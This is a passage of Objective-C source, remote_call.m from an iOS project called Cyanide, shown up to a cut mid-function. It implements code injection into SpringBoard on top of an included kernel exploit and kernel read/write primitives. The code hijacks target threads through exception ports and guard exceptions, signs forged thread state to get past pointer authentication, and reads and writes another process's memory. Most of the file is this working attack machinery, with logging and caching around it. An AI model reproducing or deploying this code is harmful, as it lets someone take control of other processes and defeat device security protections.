//
//  remote_call.m
//  Cyanide
//
//  Created by seo on 3/29/26.
//

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <pthread.h>
#import <errno.h>
#import <sys/socket.h>
#import <sys/un.h>
#import <sys/mman.h>
#import <unistd.h>
#import <stdint.h>
#import <stdlib.h>
#import <string.h>
#import <sys/sysctl.h>

#import "RemoteCall.h"
#import "VPhoneDebug.h"
#import "VM.h"
#import "Exception.h"
#import "PAC.h"
#import "Thread.h"
#import "MigFilterBypassThread.h"
#import "../../kexploit/kexploit_opa334.h"
#import "../../kexploit/krw.h"
#import "../../kexploit/offsets.h"
#import "../../kexploit/kutils.h"
#import "../../kexploit/xpaci.h"
#import "../../kexploit/terminus_bridge.h"
#import "../../utils/process.h"

extern bool gIsPACSupported;
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t address, mach_vm_size_t size);

// xnu-10002.81.5/osfmk/kern/exc_guard.h
#define EXC_GUARD_ENCODE_TYPE(code, type) \
    ((code) |= (((uint64_t)(type) & 0x7ull) << 61))
#define EXC_GUARD_ENCODE_FLAVOR(code, flavor) \
    ((code) |= (((uint64_t)(flavor) & 0x1fffffffull) << 32))
#define EXC_GUARD_ENCODE_TARGET(code, target) \
    ((code) |= (((uint64_t)(target) & 0xffffffffull)))


// xnu-10002.81.5/osfmk/mach/arm/_structs.h
#define __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK 0xff000000
#define __DARWIN_ARM_THREAD_STATE64_FLAGS_IB_SIGNED_LR 0x2
#define __DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_PC 0x4
#define __DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_LR 0x8

// from pe_main.js
#define SHMEM_CACHE_SIZE                2048
#define FAKE_PC_TROJAN_CREATOR          0x101
#define FAKE_LR_TROJAN_CREATOR          0x201
#define FAKE_PC_TROJAN                  0x301
#define FAKE_LR_TROJAN                  0x401

// Same monotonic microsecond clock as now_us() in SpringBoardOverlay.m, kept
// separate so RemoteCall.m does not have to know about the overlay.
static uint64_t rc_now_us(void) {
    static mach_timebase_info_data_t tb;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ mach_timebase_info(&tb); });
    return (mach_absolute_time() * tb.numer / tb.denom) / 1000ULL;
}

// Per-call cost breakdown. Pure instrumentation: it reads three timestamps the
// caller already had and adds them up. No branch here can change what a remote
// call does, and nothing here can change how many remote calls are made.
//
// [SB-PUSH] measured the whole publish at 52-78ms with 7-11 calls in it, which
// is 5.8ms per call against a 16.7ms budget for 60Hz. That number says the cost
// is in the transport, not in the subpath count, but it does not say WHICH part
// of the transport. Until this line exists the candidates are a guess, and the
// previous two guesses (a stale "expect 0x301" string, and r_settle on a path
// that does not use it) were both wrong.
//
// w1   wait_exception for the park
// pac  sign_state, which calls remote_pac twice (pc and lr)
// w2   wait_exception for the result
// rest everything else in the call, reply_with_state included
static uint64_t s_ccW1US, s_ccSignUS, s_ccW2US, s_ccRestUS, s_ccN, s_ccAtUS;
static RCPerfSnapshot g_rcPerfSnap = {0};

void RCGetPerfSnapshot(RCPerfSnapshot *out) {
    if (!out) return;
    *out = g_rcPerfSnap;
}

static void rc_note_call_cost(uint64_t tStart, uint64_t tW1, uint64_t tSign) {
    const uint64_t now = rc_now_us();
    s_ccW1US   += (tW1   - tStart);
    s_ccSignUS += (tSign - tW1);
    s_ccW2US   += (now   - tSign);
    s_ccN++;
    if (now - s_ccAtUS < 1000000ULL) return;
    const uint64_t win = now - s_ccAtUS;
    const uint64_t total = s_ccW1US + s_ccSignUS + s_ccW2US;
    s_ccRestUS = (s_ccN && total / s_ccN < win / s_ccN)
        ? (win - total) : 0;   // wall time in the call minus the parts we timed
    s_ccAtUS = now;
    g_rcPerfSnap.callsPerSec = (uint32_t)(win ? (s_ccN * 1000000ULL / win) : 0);
    g_rcPerfSnap.perCallUS   = (uint32_t)(s_ccN ? (total / s_ccN) : 0);
    g_rcPerfSnap.w1US        = (uint32_t)(s_ccN ? (s_ccW1US / s_ccN) : 0);
    g_rcPerfSnap.pacUS       = (uint32_t)(s_ccN ? (s_ccSignUS / s_ccN) : 0);
    g_rcPerfSnap.w2US        = (uint32_t)(s_ccN ? (s_ccW2US / s_ccN) : 0);
    // PUSH-CALL, not SB-CALL. The tag is the only thing that decides whether
    // this line survives the log filter, and the filter that matters here is
    // the one on PUSH. A cost breakdown nobody can see is not a measurement.
    NSLog(@"[PUSH-CALL] n=%llu per=%lluus w1=%lluus pac=%lluus w2=%lluus rest=%lluus win=%llums",
          (unsigned long long)s_ccN,
          (unsigned long long)(s_ccN ? win / s_ccN : 0),
          (unsigned long long)(s_ccN ? s_ccW1US / s_ccN : 0),
          (unsigned long long)(s_ccN ? s_ccSignUS / s_ccN : 0),
          (unsigned long long)(s_ccN ? s_ccW2US / s_ccN : 0),
          (unsigned long long)(s_ccN ? s_ccRestUS / s_ccN : 0),
          (unsigned long long)(win / 1000ULL));
    s_ccW1US = s_ccSignUS = s_ccW2US = s_ccRestUS = s_ccN = 0;
}

// xnu-10002.81.5/osfmk/kern/thread.h — also defined in Thread.m
#define TH_IN_MACH_EXCEPTION            0x8000

// from https://github.com/nickingravallo/Machium/blob/main/Machium/Breakpoint.h
#define BREAKPOINT_ENABLE 481
#define BREAKPOINT_DISABLE 0

uint64_t g_RC_targetProcOverride = 0;
uint64_t g_RC_gadgetPacia = 0;

static pthread_mutex_t g_universal_ipc_mutex;
static pthread_once_t g_universal_ipc_mutex_once = PTHREAD_ONCE_INIT;

static void init_universal_mutex(void)
{
    pthread_mutexattr_t attr;
    pthread_mutexattr_init(&attr);
    pthread_mutexattr_settype(&attr, PTHREAD_MUTEX_RECURSIVE);
    pthread_mutex_init(&g_universal_ipc_mutex, &attr);
    pthread_mutexattr_destroy(&attr);
}

uint64_t do_remote_call_temp_internal(int timeout, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7);
uint64_t do_remote_call_stable_addr_internal(int timeout, uint64_t pcAddr, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7);
bool remote_read_internal(uint64_t src, void *dst, uint64_t size);
bool remote_write_internal(uint64_t dst, const void *src, uint64_t size);
int destroy_remote_call_internal(void);
void abandon_remote_call_internal(void);
static NSArray<NSNumber *> *collect_all_task_threads(uint64_t taskAddr);
static NSArray<NSNumber *> *collect_all_task_threads_checked(uint64_t taskAddr, bool *outCleanComplete);

static __thread RemoteCallInitFailure g_RC_lastInitFailure = RemoteCallInitFailureNone;
static __thread uint32_t g_RC_lastInitFailurePid = 0;

typedef struct RemoteCallState {
    uint64_t taskAddr;
    bool creatingExtraThread;
    mach_port_t firstExceptionPort;
    mach_port_t secondExceptionPort;
    uint64_t firstExceptionPortAddr;
    uint64_t secondExceptionPortAddr;
    pthread_t dummyThread;
    mach_port_t dummyThreadMach;
    uint64_t dummyThreadAddr;
    uint64_t dummyThreadTro;
    uint64_t selfThreadAddr;
    uint32_t selfThreadCtid;
    arm_thread_state64_internal originalState;
    arm_thread_state64_internal callOriginalState;
    uint64_t vmMap;
    uint64_t callThreadAddr;
    uint64_t trojanThreadAddr;
    int pid;
    bool success;
    NSMutableArray<NSNumber *> *threadList;
    uint64_t trojanMem;
    struct VMShmem shmemCache[SHMEM_CACHE_SIZE];
    uint64_t shmemUseCounter[SHMEM_CACHE_SIZE];
    uint16_t shmemIndex[SHMEM_CACHE_SIZE][4]; // slot+1 (0=empty), 4-way set-associative index
    uint64_t shmemClock;
    uint64_t shmemEvictions;
    int firstExceptionTimeoutMS;
    int stableExceptionTimeoutFloorMS;
    bool originalThreadOnly;
    bool borrowedCallThread;
    bool vphoneBridge;
    // Two latches about a thread that is running inside SpringBoard right now.
    //
    // crossingPoisoned: a crossing timed out waiting for that thread's sentinel
    // fault and the fault was never reaped, so the port queue no longer matches
    // the crossings. Hijacking the thread in that state resumes it with a state
    // belonging to a different call, and the address it then executes is one
    // nobody chose.
    //
    // wedgeKeepPorts: restore_trojan_thread failed, so the thread is still alive in
    // SpringBoard, still sitting on one of our sentinels, and the two exception
    // ports are the only thing that can catch it waking up. Destroying a receive
    // right is enough to cause that even though the kernel keeps the port object
    // alive, because SpringBoard holds a reference to it: with no receive right
    // left the exception has nowhere to go, the kernel treats it as unhandled, and
    // SpringBoard takes a SIGBUS. That is the crash this was written for.
    bool crossingPoisoned;
    bool wedgeKeepPorts;
    bool creatorParkAbortedUnchanged;
} RemoteCallState;

static RemoteCallState g_RC_defaultState = { .success = true, .stableExceptionTimeoutFloorMS = 10000 };
static __thread RemoteCallState *g_RC_currentState;

@interface RemoteCallSession ()
- (RemoteCallState *)remoteCallStatePointer;
@end

static RemoteCallState *remote_call_current_state(void)
{
    if (!g_RC_currentState)
        g_RC_currentState = &g_RC_defaultState;
    return g_RC_currentState;
}

static RemoteCallState *remote_call_push_state(RemoteCallState *state)
{
    RemoteCallState *previous = remote_call_current_state();
    g_RC_currentState = state ?: &g_RC_defaultState;
    return previous;
}

static void remote_call_pop_state(RemoteCallState *previous)
{
    g_RC_currentState = previous ?: &g_RC_defaultState;
}

#define g_RC_taskAddr              (remote_call_current_state()->taskAddr)
#define g_RC_creatingExtraThread   (remote_call_current_state()->creatingExtraThread)
#define g_RC_firstExceptionPort    (remote_call_current_state()->firstExceptionPort)
#define g_RC_secondExceptionPort   (remote_call_current_state()->secondExceptionPort)
#define g_RC_firstExceptionPortAddr  (remote_call_current_state()->firstExceptionPortAddr)
#define g_RC_secondExceptionPortAddr (remote_call_current_state()->secondExceptionPortAddr)
#define g_RC_dummyThread           (remote_call_current_state()->dummyThread)
#define g_RC_dummyThreadMach       (remote_call_current_state()->dummyThreadMach)
#define g_RC_dummyThreadAddr       (remote_call_current_state()->dummyThreadAddr)
#define g_RC_dummyThreadTro        (remote_call_current_state()->dummyThreadTro)
#define g_RC_selfThreadAddr        (remote_call_current_state()->selfThreadAddr)
#define g_RC_selfThreadCtid        (remote_call_current_state()->selfThreadCtid)
#define g_RC_originalState         (remote_call_current_state()->originalState)
#define g_RC_callOriginalState     (remote_call_current_state()->callOriginalState)
#define g_RC_vmMap                 (remote_call_current_state()->vmMap)
#define g_RC_callThreadAddr        (remote_call_current_state()->callThreadAddr)
#define g_RC_trojanThreadAddr      (remote_call_current_state()->trojanThreadAddr)
#define g_RC_pid                   (remote_call_current_state()->pid)
#define g_RC_success               (remote_call_current_state()->success)
#define g_RC_threadList            (remote_call_current_state()->threadList)
#define g_RC_trojanMem             (remote_call_current_state()->trojanMem)
#define g_RC_shmemCache            (remote_call_current_state()->shmemCache)
#define g_RC_shmemUseCounter       (remote_call_current_state()->shmemUseCounter)
#define g_RC_shmemIndex            (remote_call_current_state()->shmemIndex)
#define g_RC_shmemClock            (remote_call_current_state()->shmemClock)
#define g_RC_shmemEvictions        (remote_call_current_state()->shmemEvictions)
#define g_RC_firstExceptionTimeoutMS (remote_call_current_state()->firstExceptionTimeoutMS)
#define g_RC_stableExceptionTimeoutFloorMS (remote_call_current_state()->stableExceptionTimeoutFloorMS)
#define g_RC_originalThreadOnly      (remote_call_current_state()->originalThreadOnly)
#define g_RC_borrowedCallThread      (remote_call_current_state()->borrowedCallThread)
#define g_RC_vphoneBridge            (remote_call_current_state()->vphoneBridge)
#define g_RC_crossingPoisoned        (remote_call_current_state()->crossingPoisoned)
#define g_RC_wedgeKeepPorts          (remote_call_current_state()->wedgeKeepPorts)
#define g_RC_creatorParkAbortedUnchanged (remote_call_current_state()->creatorParkAbortedUnchanged)

static void remote_call_note_init_failure(RemoteCallInitFailure failure, uint32_t pid)
{
    g_RC_lastInitFailure = failure;
    g_RC_lastInitFailurePid = pid;
}

RemoteCallInitFailure remote_call_last_init_failure(void)
{
    return g_RC_lastInitFailure;
}

uint32_t remote_call_last_init_failure_pid(void)
{
    return g_RC_lastInitFailurePid;
}

const char *remote_call_init_failure_description(RemoteCallInitFailure failure)
{
    switch (failure) {
        case RemoteCallInitFailureNone: return "none";
        case RemoteCallInitFailureKRWUnavailable: return "KRW unavailable";
        case RemoteCallInitFailureProcessMissing: return "process not found";
        case RemoteCallInitFailureInvalidTask: return "invalid task";
        case RemoteCallInitFailureExceptionPort: return "exception port setup failed";
        case RemoteCallInitFailureTaskGuard: return "task EXC_GUARD setup failed";
        case RemoteCallInitFailureLocalThread: return "local bootstrap thread setup failed";
        case RemoteCallInitFailureNoTargetThreads: return "no injectable target threads";
        case RemoteCallInitFailureFirstExceptionTimeout: return "target did not deliver bootstrap exception";
        case RemoteCallInitFailureBootstrapGetpid: return "bootstrap getpid failed (0x101 miss / 0x201?)";
        case RemoteCallInitFailurePthreadCreate: return "pthread_create_suspended_np / mach_thread failed";
        case RemoteCallInitFailureCallThread: return "synthetic call thread kobject invalid";
        case RemoteCallInitFailureThreadResume: return "thread_resume synthetic failed";
        case RemoteCallInitFailureRestoreOriginal: return "restore original after pthread failed";
        case RemoteCallInitFailureOther: return "other RemoteCall init failure";
    }
    return "unknown RemoteCall init failure";
}

static bool remote_call_verbose_logging(void)
{
    const char *env = getenv("RC_VERBOSE");
    return env && env[0] && strcmp(env, "0") != 0;
}

static char g_RC_lastDiag[512] = {0};
static char g_RC_bridgeDiag[160] = {0};
static char g_RC_failDiag[512] = {0};
static char g_RC_combinedDiag[896] = {0};
static remote_call_log_fn g_RC_diagLogCb = NULL;

void remote_call_set_diag_log_cb(remote_call_log_fn cb) {
    g_RC_diagLogCb = cb;
}

const char *remote_call_last_diag(void) {
    if (g_RC_failDiag[0]) {
        if (g_RC_bridgeDiag[0]) {
            snprintf(g_RC_combinedDiag, sizeof(g_RC_combinedDiag),
                     "%s | %s", g_RC_bridgeDiag, g_RC_failDiag);
        } else {
            snprintf(g_RC_combinedDiag, sizeof(g_RC_combinedDiag),
                     "%s", g_RC_failDiag);
        }
        return g_RC_combinedDiag;
    }
    if (g_RC_bridgeDiag[0] && g_RC_lastDiag[0] && !strstr(g_RC_lastDiag, g_RC_bridgeDiag)) {
        snprintf(g_RC_combinedDiag, sizeof(g_RC_combinedDiag),
                 "%s | %s", g_RC_bridgeDiag, g_RC_lastDiag);
        return g_RC_combinedDiag;
    }
    return g_RC_lastDiag;
}

#define RC_DEBUG(...) do { if (remote_call_verbose_logging()) printf(__VA_ARGS__); } while (0)
// 3uTools Realtime Log catches NSLog; plain printf is often invisible there.
#define RC_DIAG(fmt, ...) do { \
        char _rc_diag_buf[1024]; \
        snprintf(_rc_diag_buf, sizeof(_rc_diag_buf), "[RemoteCall] DIAG " fmt, ##__VA_ARGS__); \
        strlcpy(g_RC_lastDiag, _rc_diag_buf, sizeof(g_RC_lastDiag)); \
        NSLog(@"%s", _rc_diag_buf); \
        remote_call_log_fn _cb = g_RC_diagLogCb; \
        if (_cb) _cb(_rc_diag_buf); \
    } while (0)
#define RC_BRIDGE_DIAG(fmt, ...) do { \
        snprintf(g_RC_bridgeDiag, sizeof(g_RC_bridgeDiag), fmt, ##__VA_ARGS__); \
    } while (0)
#define RC_FAIL_DIAG(fmt, ...) do { \
        if (!g_RC_failDiag[0]) { \
            snprintf(g_RC_failDiag, sizeof(g_RC_failDiag), fmt, ##__VA_ARGS__); \
        } \
    } while (0)

static bool remote_call_should_log_result(const char *name, bool stable)
{
    if (remote_call_verbose_logging())
        return true;

    if (!name)
        return true;

    static const char *quietSymbols[] = {
        // The overlay draws with these and nothing else, 7 to 11 times per
        // publish. They were missing here, so every single drawing call printed
        // its return value to stderr, and stderr is unbuffered when it is a
        // pipe, so that is a write syscall per call on the frame path.
        "CGPathCreateMutable",
        "CGPathAddRects",
        "CGPathAddLines",
        "CGPathRelease",
        "malloc",
        "free",
        "objc_msgSend",
        "objc_msgSendSuper",
        "objc_msgSendSuper2",
        "sel_registerName",
        "sel_getUid",
        "objc_getClass",
        "objc_lookUpClass",
        "objc_allocateClassPair",
        "object_getClass",
        "object_getClassName",
        "class_getName",
        "class_getSuperclass",
        "class_getInstanceMethod",
        "class_getClassMethod",
        "class_getInstanceVariable",
        "class_getInstanceSize",
        "class_respondsToSelector",
        "method_getTypeEncoding",
        "method_getName",
        "method_getImplementation",
        "ivar_getOffset",
        "ivar_getName",
        "ivar_getTypeEncoding",
        "strdup",
        "strcmp",
        "strlen",
        "memcpy",
        "memcmp",
        "CFStringCreateWithCString",
        "CFStringCreateWithCStringNoCopy",
        "CFStringGetCStringPtr",
        "CFStringGetLength",
        "CFNumberGetValue",
        "CFRelease",
        "CFRetain",
        "dlopen",
        "dlsym",
        "dladdr",
        "IOServiceMatching",
        "IOServiceGetMatchingService",
        "IORegistryEntryCreateCFProperty",
        "IOObjectRelease",
        "memset",
        "getpid",
        "pthread_create_suspended_np",
        "pthread_mach_thread_np",
        "thread_resume",
        "mmap",
        "sandbox_extension_issue_file",
        "sandbox_extension_issue_file_to_process",
        "sandbox_extension_consume",
    };

    for (size_t i = 0; i < sizeof(quietSymbols) / sizeof(quietSymbols[0]); i++) {
        if (strcmp(name, quietSymbols[i]) == 0)
            return false;
    }

    // Log-once symbols: emit the first invocation so it's visible in the log,
    // then go silent so per-window / per-iteration loops don't flood. CAS
    // means concurrent first-callers never both win.
    static struct { const char *name; volatile int logged; } logOnceTable[] = {
        { "objc_setAssociatedObject", 0 },
        { "objc_getAssociatedObject", 0 },
    };
    for (size_t i = 0; i < sizeof(logOnceTable) / sizeof(logOnceTable[0]); i++) {
        if (strcmp(name, logOnceTable[i].name) == 0) {
            return __sync_bool_compare_and_swap(&logOnceTable[i].logged, 0, 1);
        }
    }

    if (!stable)
        return true;

    return true;
}

#define CY_VPHONE_BRIDGE_MAGIC 0x43595342u
#define CY_VPHONE_BRIDGE_SOCK "/private/var/mobile/Library/Caches/com.zeroxjf.cyanide.vphone-springboard.sock"

typedef struct __attribute__((packed)) {
    uint32_t magic;
    uint32_t op;
    uint64_t addr;
    uint64_t size;
    uint64_t args[8];
    char name[128];
} CYVPhoneBridgeRequest;

typedef struct __attribute__((packed)) {
    uint32_t magic;
    uint32_t status;
    uint64_t result;
    uint64_t extra;
} CYVPhoneBridgeResponse;

static bool rc_read_full_fd(int fd, void *buf, size_t len)
{
    uint8_t *p = (uint8_t *)buf;
    while (len > 0) {
        ssize_t n = read(fd, p, len);
        if (n == 0) return false;
        if (n < 0) {
            if (errno == EINTR) continue;
            return false;
        }
        p += (size_t)n;
        len -= (size_t)n;
    }
    return true;
}

static bool rc_write_full_fd(int fd, const void *buf, size_t len)
{
    const uint8_t *p = (const uint8_t *)buf;
    while (len > 0) {
        ssize_t n = write(fd, p, len);
        if (n < 0) {
            if (errno == EINTR) continue;
            return false;
        }
        if (n == 0) return false;
        p += (size_t)n;
        len -= (size_t)n;
    }
    return true;
}

static int rc_vphone_bridge_connect(void)
{
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) return -1;

    struct sockaddr_un sun;
    memset(&sun, 0, sizeof(sun));
    sun.sun_family = AF_UNIX;
    strlcpy(sun.sun_path, CY_VPHONE_BRIDGE_SOCK, sizeof(sun.sun_path));
    if (connect(fd, (struct sockaddr *)&sun, sizeof(sun)) != 0) {
        close(fd);
        return -1;
    }
    return fd;
}

static bool rc_vphone_bridge_request(CYVPhoneBridgeRequest *req,
                                     CYVPhoneBridgeResponse *resp,
                                     const void *writeData,
                                     void *readData)
{
    if (!req || !resp) return false;
    req->magic = CY_VPHONE_BRIDGE_MAGIC;

    int fd = rc_vphone_bridge_connect();
    if (fd < 0) {
        printf("[VPHONE-BRIDGE] connect failed errno=%d\n", errno);
        return false;
    }

    bool ok = rc_write_full_fd(fd, req, sizeof(*req));
    if (ok && writeData && req->op == 5 && req->size)
        ok = rc_write_full_fd(fd, writeData, (size_t)req->size);
    if (ok)
        ok = rc_read_full_fd(fd, resp, sizeof(*resp));
    if (ok && resp->magic != CY_VPHONE_BRIDGE_MAGIC)
        ok = false;
    if (ok && readData && req->op == 4 && resp->status == 0 && resp->extra)
        ok = rc_read_full_fd(fd, readData, (size_t)resp->extra);

    close(fd);
    return ok;
}

static bool rc_vphone_bridge_ping(void)
{
    CYVPhoneBridgeRequest req = { .op = 1 };
    CYVPhoneBridgeResponse resp = {0};
    return rc_vphone_bridge_request(&req, &resp, NULL, NULL) &&
           resp.status == 0 && resp.result == 1;
}

static uint64_t rc_vphone_bridge_call(uint32_t op, uint64_t pcAddr, const char *name,
                                      uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
                                      uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    CYVPhoneBridgeRequest req = {0};
    CYVPhoneBridgeResponse resp = {0};
    req.op = op;
    req.addr = pcAddr;
    req.args[0] = x0; req.args[1] = x1; req.args[2] = x2; req.args[3] = x3;
    req.args[4] = x4; req.args[5] = x5; req.args[6] = x6; req.args[7] = x7;
    if (name && name[0])
        strlcpy(req.name, name, sizeof(req.name));

    if (!rc_vphone_bridge_request(&req, &resp, NULL, NULL) || resp.status != 0) {
        printf("[VPHONE-BRIDGE] call failed op=%u name=%s addr=%#llx status=%u\n",
               op, name ?: "(null)", pcAddr, resp.status);
        g_RC_success = false;
        return 0;
    }
    return resp.result;
}

static bool rc_vphone_bridge_unsafe_addr_call_name(const char *name)
{
    if (!name || !name[0]) return false;

    static const char *blocked[] = {
        "IOServiceMatching",
        "IOServiceGetMatchingService",
        "IORegistryEntryCreateCFProperty",
        "IOObjectRelease",
        "SBWorkspaceKillApplication",
    };
    for (size_t i = 0; i < sizeof(blocked) / sizeof(blocked[0]); i++) {
        if (strcmp(name, blocked[i]) == 0) return true;
    }
    return false;
}

static bool rc_vphone_bridge_read(uint64_t src, void *dst, uint64_t size)
{
    if (!dst || size == 0) return true;
    if (size > 0x100000) return false;
    CYVPhoneBridgeRequest req = { .op = 4, .addr = src, .size = size };
    CYVPhoneBridgeResponse resp = {0};
    bool ok = rc_vphone_bridge_request(&req, &resp, NULL, dst) &&
              resp.status == 0 && resp.extra == size;
    if (!ok) g_RC_success = false;
    return ok;
}

static bool rc_vphone_bridge_write(uint64_t dst, const void *src, uint64_t size)
{
    if (!src || size == 0) return true;
    if (size > 0x100000) return false;
    CYVPhoneBridgeRequest req = { .op = 5, .addr = dst, .size = size };
    CYVPhoneBridgeResponse resp = {0};
    bool ok = rc_vphone_bridge_request(&req, &resp, src, NULL) &&
              resp.status == 0;
    if (!ok) g_RC_success = false;
    return ok;
}

static inline int rc_shmem_bucket(uint64_t pageAddr)
{
    return (int)((pageAddr >> PAGE_SHIFT) & (uint64_t)(SHMEM_CACHE_SIZE - 1));
}

static inline void rc_shmem_index_insert(uint64_t pageAddr, int slot)
{
    const int b = rc_shmem_bucket(pageAddr);
    const uint16_t tag = (uint16_t)(slot + 1);
    for (int w = 0; w < 4; w++) {
        if (g_RC_shmemIndex[b][w] == tag) return;
    }
    for (int w = 0; w < 4; w++) {
        if (g_RC_shmemIndex[b][w] == 0) {
            g_RC_shmemIndex[b][w] = tag;
            return;
        }
    }
    for (int w = 0; w < 3; w++) {
        g_RC_shmemIndex[b][w] = g_RC_shmemIndex[b][w + 1];
    }
    g_RC_shmemIndex[b][3] = tag;
}

static inline void rc_shmem_index_remove(uint64_t pageAddr, int slot)
{
    if (!pageAddr) return;
    const int b = rc_shmem_bucket(pageAddr);
    const uint16_t tag = (uint16_t)(slot + 1);
    for (int w = 0; w < 4; w++) {
        if (g_RC_shmemIndex[b][w] == tag) {
            g_RC_shmemIndex[b][w] = 0;
        }
    }
}

static void release_shmem_slot(int i)
{
    if (i < 0 || i >= SHMEM_CACHE_SIZE) return;
    if (g_RC_shmemCache[i].used && g_RC_shmemCache[i].remoteAddress) {
        rc_shmem_index_remove(g_RC_shmemCache[i].remoteAddress, i);
    }
    if (g_RC_shmemCache[i].localAddress) {
        mach_vm_deallocate(mach_task_self_,
                           (mach_vm_address_t)g_RC_shmemCache[i].localAddress,
                           PAGE_SIZE);
    }
    if (g_RC_shmemCache[i].port) {
        mach_port_deallocate(mach_task_self_, (mach_port_name_t)g_RC_shmemCache[i].port);
    }
    memset(&g_RC_shmemCache[i], 0, sizeof(g_RC_shmemCache[i]));
    g_RC_shmemUseCounter[i] = 0;
}

static void clear_remote_shmem_cache(void)
{
    for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
        if (g_RC_shmemCache[i].used) release_shmem_slot(i);
    }
    memset(g_RC_shmemIndex, 0, sizeof(g_RC_shmemIndex));
    g_RC_shmemClock = 0;
    g_RC_shmemEvictions = 0;
}

static void release_oldest_shmem_slots(int maxToEvict)
{
    for (int n = 0; n < maxToEvict; n++) {
        int oldestSlot = -1;
        uint64_t oldestUse = UINT64_MAX;
        for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
            if (!g_RC_shmemCache[i].used) continue;
            if (g_RC_shmemUseCounter[i] < oldestUse) {
                oldestUse = g_RC_shmemUseCounter[i];
                oldestSlot = i;
            }
        }
        if (oldestSlot < 0) break;
        release_shmem_slot(oldestSlot);
    }
}

// Exposed so remote_objc.m can drop a stale alias before injecting a string.
// The cache is what lets remote_write land in a mapping that is no longer the
// target's live page; r_alloc_str() in remote/remote_objc.m relies on this.
void remote_clear_shmem_cache(void)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    clear_remote_shmem_cache();
    pthread_mutex_unlock(&g_universal_ipc_mutex);
}

void remote_invalidate_shmem_range(uint64_t remoteAddr, uint64_t size)
{
    if (!remoteAddr || !size) return;
    remoteAddr = native_strip(remoteAddr);
    uint64_t startPage = remoteAddr & ~PAGE_MASK;
    uint64_t endPage = (remoteAddr + size - 1) & ~PAGE_MASK;
    if (endPage < startPage) return;

    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
        if (!g_RC_shmemCache[i].used) continue;
        uint64_t p = g_RC_shmemCache[i].remoteAddress;
        if (p >= startPage && p <= endPage) {
            release_shmem_slot(i);
        }
    }
    pthread_mutex_unlock(&g_universal_ipc_mutex);
}

static uint32_t reap_dead_port_names(const char *reason)
{
    mach_port_name_array_t names = NULL;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t namesCount = 0;
    mach_msg_type_number_t typesCount = 0;
    kern_return_t kr = mach_port_names(mach_task_self_, &names, &namesCount, &types, &typesCount);
    if (kr != KERN_SUCCESS) return 0;

    mach_msg_type_number_t limit = namesCount < typesCount ? namesCount : typesCount;
    uint32_t dead = 0;
    for (mach_msg_type_number_t i = 0; i < limit; i++) {
        if ((types[i] & MACH_PORT_TYPE_DEAD_NAME) == 0) continue;
        if (mach_port_deallocate(mach_task_self_, names[i]) == KERN_SUCCESS) {
            dead++;
        }
    }

    if (dead && remote_call_verbose_logging()) {
        static volatile uint64_t reapTotal = 0;
        static volatile uint64_t reapEvents = 0;
        uint64_t total = __sync_add_and_fetch(&reapTotal, dead);
        uint64_t events = __sync_add_and_fetch(&reapEvents, 1);
        printf("[RemoteCall] reaped %u ports current=%u cumulative=%llu events=%llu\n",
               dead, namesCount, (unsigned long long)total, (unsigned long long)events);
    }

    if (names) {
        vm_deallocate(mach_task_self_,
                      (vm_address_t)names,
                      (vm_size_t)namesCount * sizeof(mach_port_name_t));
    }
    if (types) {
        vm_deallocate(mach_task_self_,
                      (vm_address_t)types,
                      (vm_size_t)typesCount * sizeof(mach_port_type_t));
    }
    return dead;
}

static void reap_dead_port_names_if_needed(const char *reason)
{
    static volatile uint32_t signCount = 0;
    static volatile int32_t reapInFlight = 0;
    uint32_t count = __sync_add_and_fetch(&signCount, 1);
    if ((count & 0x3fff) != 0) return;
    if (!__sync_bool_compare_and_swap(&reapInFlight, 0, 1)) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        (void)reap_dead_port_names(reason);
        __sync_lock_release(&reapInFlight);
    });
}

#define TH_IN_MACH_EXCEPTION_BIT 0x8000U
#define ARM_MACHINE_THREAD_DISABLE_USER_JOP_BIT 0x1U

static uint64_t g_RC_selftestLocalThreadAddr = 0;
static uint32_t g_RC_disableJopMask = ARM_MACHINE_THREAD_DISABLE_USER_JOP_BIT;
static uint32_t g_RC_verifiedMachineFlagsOff = 0;
static uint32_t g_RC_verifiedMachineFlagsMask = ARM_MACHINE_THREAD_DISABLE_USER_JOP_BIT;
static bool g_RC_preferBorrowedCallThread = false;
static uint64_t g_RC_borrowedCandOrigFlagsThread = 0;
static uint32_t g_RC_borrowedCandOrigFlags = 0;
static bool g_RC_borrowedCandOrigFlagsValid = false;
static uint64_t g_RC_trojanOrigFlagsThread = 0;
static uint32_t g_RC_trojanOrigFlags = 0;
static bool g_RC_trojanOrigFlagsValid = false;

static void rc_current_os_version(char *outBuf, size_t cap)
{
    if (!outBuf || cap == 0) return;
    outBuf[0] = '\0';
    size_t len = cap - 1;
    if (sysctlbyname("kern.osversion", outBuf, &len, NULL, 0) != 0 || len == 0) {
        outBuf[0] = '\0';
        return;
    }
    if (len >= cap) len = cap - 1;
    outBuf[len] = '\0';
}

static bool rc_thread_has_disabled_user_jop(uint64_t threadAddr)
{
    if (!threadAddr || !is_kaddr_valid(threadAddr)) {
        return false;
    }
    if (!terminus_is_active() && gIsPACSupported && !pac_is_local_active() &&
        threadAddr == g_RC_selftestLocalThreadAddr) {
        return true;
    }
    if (off_thread_machine_flags != 0) {
